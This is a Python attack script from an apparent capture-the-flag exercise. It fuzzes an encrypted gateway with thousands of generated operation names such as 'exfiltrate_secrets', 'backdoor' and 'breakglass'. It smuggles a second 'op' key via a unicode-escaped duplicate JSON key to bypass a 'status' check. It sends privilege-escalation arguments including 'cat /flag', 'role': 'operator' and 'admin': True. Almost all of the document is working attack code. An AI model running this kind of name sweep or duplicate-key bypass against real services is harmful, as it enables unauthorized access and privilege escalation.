#!/usr/bin/env python3
"""Sweep new single-word and verb_noun op names (missing from prior lists) with rich args."""
import sys, json, os, glob, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

VERBS = ["look", "glance", "observe", "monitor", "sample", "scan", "survey", "examine", "diagnose",
         "benchmark", "measure", "harvest", "capture", "snoop", "spy", "stalk", "follow", "locate",
         "enquire", "inquire", "ask", "tell", "display", "unveil", "expose", "browse", "scroll",
         "thumb", "flip", "page", "leaf", "consult", "reference", "retrieve", "recover", "rescue",
         "smuggle", "extract", "exfiltrate", "exfil", "steal", "take", "borrow", "claim", "redeem",
         "enroll", "register", "signup", "signin", "login", "logout", "connect", "attach", "detach",
         "enter", "exit", "leave", "unlock", "lock", "unseal", "seal", "crack", "break", "open_file"]
OBJS = ["flag", "box", "file", "files", "access", "operator", "secret", "secrets", "token", "archive",
        "logs", "config", "data", "node", "nodes", "metrics", "rules", "telemetry", "review", "incident",
        "shell", "console", "status", "info", "auth", "credential", "credentials", "key", "keys",
        "evidence", "dump", "snapshot", "session", "channel", "panel", "dashboard"]
NOUNS = ["badge", "keycard", "passkey", "clearance", "warrant", "locker", "vault", "cabinet",
         "briefcase", "clipboard", "notebook", "ledger", "dossier", "folder", "binder", "manifest",
         "inventory", "catalog", "catalogue", "index", "directory", "register", "roster", "book",
         "diary", "journal", "record", "records", "minutes", "transcript", "payload", "artifact",
         "artifacts", "evidence", "receipt", "coupon", "voucher", "ticket", "pass", "passphrase",
         "password", "pin", "otp", "handover", "watchlist", "allowlist", "denylist", "grant", "grantor",
         "grantee", "approval", "approver", "authorization", "authentication", "permit", "license",
         "licence", "mandate", "power", "privilege", "privileges", "capability", "capabilities",
         "impersonation", "delegation", "elevation", "escalation", "promotion", "upgrade", "switch",
         "override", "bypass", "backdoor", "master", "masterkey", "master_key", "skeleton", "spare",
         "emergency", "breakglass", "break_glass", "firecall", "firefighter", "jailbreak", "sidecar",
         "rootkit", "toolkit", "kit", "keyset", "keyring", "keychain", "keystore", "truststore",
         "keystore", "securestore", "secretstore", "vaultkey", "passcode", "accesscode", "access_code",
         "opcode", "op_code", "operatorcode", "operator_code", "operatorpass", "operator_pass"]

def camel(s):
    p = s.split("_")
    return p[0] + "".join(x.capitalize() for x in p[1:])

def gen():
    out = set()
    for v in VERBS:
        out.add(v)
        for o in OBJS:
            out.add(v + "_" + o); out.add(v + o.capitalize()); out.add(v + "-" + o)
        out.add(camel(v))
    for n in NOUNS:
        out.add(n); out.add(camel(n))
    return sorted(out)

def prior():
    names = set()
    for f in glob.glob('/home/thinh/ctf/bypassctf/scratch/73/bypass_names*.json') + ['/home/thinh/ctf/bypassctf/scratch/73/transcript_ops.json']:
        try: d = json.load(open(f))
        except Exception: continue
        if isinstance(d, list): names.update(x for x in d if isinstance(x, str))
    return names

RICH = {"path": "/flag", "file": "/flag", "filename": "/flag", "cmd": "cat /flag", "q": "flag",
        "id": "R0000", "channel": "oa", "role": "operator", "scope": "operator", "access": "oa",
        "level": "oa", "typ": "operator", "as": "operator", "operator": True, "admin": True,
        "node": "tele-a1", "host": "tele-a1", "reason": "incident review", "code": 126}

def call_raw(g, pt):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    return g.gateway_raw(env)

def main():
    cands = [x for x in gen() if x not in prior()]
    mode = sys.argv[1] if len(sys.argv) > 1 else "singles"
    if mode == "singles":
        cands = [x for x in cands if "_" not in x and "-" not in x and x.islower()]
    elif mode == "combos":
        cands = [x for x in cands if not ("_" not in x and "-" not in x and x.islower())]
    print("candidates", len(cands), flush=True)
    g = gw.Gateway(); g.boot()
    hits = 0; n = 0
    for name in cands:
        pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(RICH) + '}').encode()
        try: st, _, body = call_raw(g, pt)
        except Exception as e:
            print("EXC", name, repr(e)[:40], flush=True); time.sleep(1.0); continue
        n += 1
        if not (st == 400 and b"bad envelope" in body):
            hits += 1; print("HIT", name, "=>", st, body[:250], flush=True)
        time.sleep(0.4)
        if n % 100 == 0: print("progress", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
